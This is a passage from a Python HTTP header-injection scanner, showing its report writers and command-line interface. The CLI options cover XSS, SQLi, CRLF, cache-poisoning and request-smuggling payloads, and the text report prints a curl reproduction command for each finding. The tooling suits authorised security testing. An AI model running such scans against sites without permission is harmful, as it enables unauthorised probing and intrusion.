                "stack_hints":        self.run.baseline.get("stack_hints", []),
                "waf_cdn":            self.run.baseline.get("waf_cdn_hints", []),
                "sec_missing":        self.run.baseline.get("security_headers_missing", []),
                "discovered_headers": self.run.baseline.get("discovered_headers", []),
            },
            "summary": {
                "total":     len(findings),
                "confirmed": sum(1 for f in findings if f["confirmed"]),
                "CRITICAL":  sum(1 for f in findings if f["severity"] == "CRITICAL"),
                "HIGH":      sum(1 for f in findings if f["severity"] == "HIGH"),
                "MEDIUM":    sum(1 for f in findings if f["severity"] == "MEDIUM"),
                "LOW":       sum(1 for f in findings if f["severity"] == "LOW"),
            },
            "findings": findings,
        }
        with open(path, "w", encoding="utf-8") as fh:
            json.dump(doc, fh, indent=2)
        live_ok(f"JSON report saved → {path}")

    def save_txt(self, path: str) -> None:
        findings = self._all_conditions()
        W = 80
        lines = [
            "=" * W,
            " HeaderInjection_Detector — Scan Report".center(W),
            f" Agent: {self.AGENT_ID}".center(W),
            f" Target : {self.run.target}".center(W),
            f" Started: {self.run.started}".center(W),
            f" Completed: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}".center(W),
            "=" * W, "",
            "  BASELINE",
            "  " + "─" * 40,
            f"  Status Code  : {self.run.baseline.get('status_code')}",
            f"  Server       : {self.run.baseline.get('server')}",
            f"  Response Time: {self.run.baseline.get('response_time')}s",
            f"  Stack Hints  : {self.run.baseline.get('stack_hints', [])}",
            f"  WAF/CDN      : {self.run.baseline.get('waf_cdn_hints', [])}",
            f"  Sec Missing  : {self.run.baseline.get('security_headers_missing', [])}",
            "",
            "  DISCOVERED CUSTOM HEADERS",
            "  " + "─" * 40,
        ]
        discovered = self.run.baseline.get("discovered_headers", [])
        if discovered:
            for d in discovered:
                lines.append(
                    f"  [{d['source'].upper():<22}] "
                    f"{d['name']:<35} affinity={d['affinity']}"
                )
                if d.get("note"):
                    lines.append(f"    Note: {d['note']}")
        else:
            lines.append("  None discovered.")
        lines += [
            "  SUMMARY",
            "  " + "─" * 40,
            f"  Total Findings : {len(findings)}",
            f"  Confirmed      : {sum(1 for f in findings if f['confirmed'])}",
            f"  Suspected      : {sum(1 for f in findings if not f['confirmed'])}",
        ]
        for sev in ("CRITICAL", "HIGH", "MEDIUM", "LOW"):
            cnt = sum(1 for f in findings if f["severity"] == sev)
            lines.append(f"  {sev:<12} : {cnt}")
        lines.append("")

        for i, f in enumerate(findings, 1):
            lines += [
                f"  {'─' * (W - 4)}",
                f"  Finding #{i}  [{f['severity']}]  {f['vuln_type']}",
                f"  {'─' * (W - 4)}",
                f"  Header        : {f['header']}",
                f"  Vuln Type     : {f['vuln_type']}",
                f"  Severity      : {f['severity']}",
                f"  Confirmed     : {'Yes' if f['confirmed'] else 'Suspected'}",
                f"  Rule          : {f['rule']}",
                f"  HTTP Status   : {f['status_code']}",
                f"  Response Time : {f['response_time']}s",
                f"  Payload       : {safe_text(f['payload'], 120)}",
                f"  Indicator     : {safe_text(f['indicator'], 400)}",
                f"  Curl Command  : curl -v -H \"{safe_text(f['header'])}: "
                f"{safe_text(f['payload'], 60)}\" "
                f"{safe_text(self.run.target)}",
                "",
            ]

        lines += ["=" * W, "  End of Report", "=" * W]
        with open(path, "w", encoding="utf-8") as fh:
            fh.write("\n".join(lines))
        live_ok(f"TXT report saved → {path}")


# ─────────────────────────────────────────────────────────────────────────────
#  SECTION 13 ── CLI ENTRY POINT
# ─────────────────────────────────────────────────────────────────────────────

def parse_args() -> argparse.Namespace:
    p = argparse.ArgumentParser(
        prog="header_injectionv6_claude.py",
        description=f"CyArt — HeaderInjection_Detector Agent 18 v{VERSION}",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  python header_injectionv6_claude.py https://target.com
  python header_injectionv6_claude.py https://target.com --xss 5 --sqli 3 --threads 5
  python header_injectionv6_claude.py https://target.com --payload-file my_payloads.txt
  python header_injectionv6_claude.py https://target.com --output json --report results
  python header_injectionv6_claude.py https://target.com --output txt  --report scan
  python header_injectionv6_claude.py https://target.com --output both --report scan
  python header_injectionv6_claude.py https://target.com --headers User-Agent X-Forwarded-For
  python header_injectionv6_claude.py https://target.com --disable sqli cache --delay 0.5
        """
    )

    p.add_argument("url",
                   help="Target URL (e.g. https://target.com)")

    # Payload limits per vuln type
    pg = p.add_argument_group("Payload limits (per vulnerability type)")
    pg.add_argument("--xss",       type=int, default=None, metavar="N",
                    help="Max XSS payloads (default: all)")
    pg.add_argument("--sqli",      type=int, default=None, metavar="N",
                    help="Max SQLi payloads")
    pg.add_argument("--crlf",      type=int, default=None, metavar="N",
                    help="Max CRLF payloads")
    pg.add_argument("--cache",     type=int, default=None, metavar="N",
                    help="Max Cache Poisoning payloads")
    pg.add_argument("--smuggling", type=int, default=None, metavar="N",
                    help="Max Request Smuggling payloads")

    # Header selection
    p.add_argument("--headers", nargs="+", metavar="HEADER",
                   help="Specific headers to test (default: all 14)")

    # Disable vuln types
    p.add_argument("--disable", nargs="+", metavar="TYPE",
                   choices=["xss", "sqli", "crlf", "cache", "smuggling"],
                   help="Disable specific vulnerability types")

    # Performance
    p.add_argument("--threads",  type=int,   default=3,
                   help="Concurrent threads (default: 3)")
    p.add_argument("--timeout",  type=float, default=10,
                   help="Request timeout seconds (default: 10)")
    p.add_argument("--delay",    type=float, default=0.3,
                   help="Delay between requests per thread (default: 0.3)")

    # Output
    p.add_argument("--output", choices=["json", "txt", "both", "none"],
                   default="both",
                   help="Output format (default: both)")
    p.add_argument("--report", default="findings_report",
                   metavar="FILENAME",
                   help="Report filename without extension (default: findings_report)")

    # Payload file
    p.add_argument("--payload-file", metavar="FILE",
                   help="Load additional payloads from file")

    # SSL
    p.add_argument("--verify-ssl", action="store_true",
                   help="Verify SSL certificates (default: off)")

    return p.parse_args()


def main():
    args = parse_args()

    # ── Validate URL ──────────────────────────────────────────────────────────
    parsed = urlparse(args.url)
    if not parsed.scheme:
        args.url = "http://" + args.url
        parsed = urlparse(args.url)
    if not parsed.netloc:
        print(f"[!] Invalid URL: {safe_text(args.url)}")
        sys.exit(1)

    if args.threads < 1:
        print("[!] --threads must be at least 1")
        sys.exit(1)
    if args.timeout <= 0:
        print("[!] --timeout must be greater than 0")
        sys.exit(1)
    if args.delay < 0:
        print("[!] --delay cannot be negative")
        sys.exit(1)
    for name in ("xss", "sqli", "crlf", "cache", "smuggling"):
        value = getattr(args, name)
        if value is not None and value < 1:
            print(f"[!] --{name} must be at least 1")
            sys.exit(1)
    if args.headers:
        normalized = [normalize_header_name(h) for h in args.headers]
        bad_headers = [h for h in normalized
                       if _INVALID_HEADER_NAME_RE.search(h)]
        if bad_headers:
            print(f"[!] Invalid header name(s): "
                  f"{', '.join(safe_text(h) for h in bad_headers)}")
            sys.exit(1)

    # ── Build config ──────────────────────────────────────────────────────────
    disabled = []
    if args.disable:
        disabled = [d.upper() for d in args.disable]
        # Map CLI names to VulnType values
        name_map = {
            "XSS": "XSS", "SQLI": "SQLi",
            "CRLF": "CRLF/Log Injection",
            "CACHE": "Cache Poisoning",
            "SMUGGLING": "Request Smuggling",
        }
        disabled = [name_map.get(d, d) for d in disabled]

    cfg = {
        "timeout":        args.timeout,
        "verify_ssl":     args.verify_ssl,
        "threads":        args.threads,
        "delay":          args.delay,
        "session_cookies":{},
        "auth_headers":   {},
        "disabled_types": disabled,
    }

    # ── Build payload limits ──────────────────────────────────────────────────
    limits = {
        VulnType.XSS:       args.xss,
        VulnType.SQLI:      args.sqli,
        VulnType.CRLF:      args.crlf,
        VulnType.CACHE:     args.cache,
        VulnType.SMUGGLING: args.smuggling,
    }

    # ── Headers to test ───────────────────────────────────────────────────────
    if args.headers:
        headers_to_test = [normalize_header_name(h) for h in args.headers]
    else:
        headers_to_test = DEFAULT_HEADERS

    # ── Load payload file ─────────────────────────────────────────────────────
    file_payloads: dict = {}
    if args.payload_file:
        file_payloads = load_payload_file(args.payload_file)
        if file_payloads is None:
            live_error("Aborting: payload file could not be loaded.")
            sys.exit(1)

    # ── Run Agent ─────────────────────────────────────────────────────────────
    agent = HeaderInjectionAgent(cfg)
    run   = agent.run(
        target_url      = args.url,
        headers_to_test = headers_to_test,
        file_payloads   = file_payloads,
        limits          = limits,
    )

    # ── Print console summary ─────────────────────────────────────────────────
    reporter = Reporter(run)
    reporter.print_summary()

    # ── Save reports ──────────────────────────────────────────────────────────
    section("OUTPUT")
    if args.output in ("json", "both"):
        reporter.save_json(args.report + ".json")

    if args.output in ("txt", "both"):
        reporter.save_txt(args.report + ".txt")

    if args.output == "none":
        live_status("No file output requested.")

    # ── Final stats ───────────────────────────────────────────────────────────
    total_reqs = sum(
        len(chain.nodes)
        for chain in run.chains
    )
    dashboard_print(
        f"\n  {C['dim']}Run ID       : {run.run_id}{C['reset']}"
    )
    dashboard_print(
        f"  {C['dim']}Total requests: {total_reqs}{C['reset']}"
    )
    dashboard_print(
        f"  {C['bold']}{C['cyan']}{'═' * 78}{C['reset']}\n"
    )


if __name__ == "__main__":
    main()
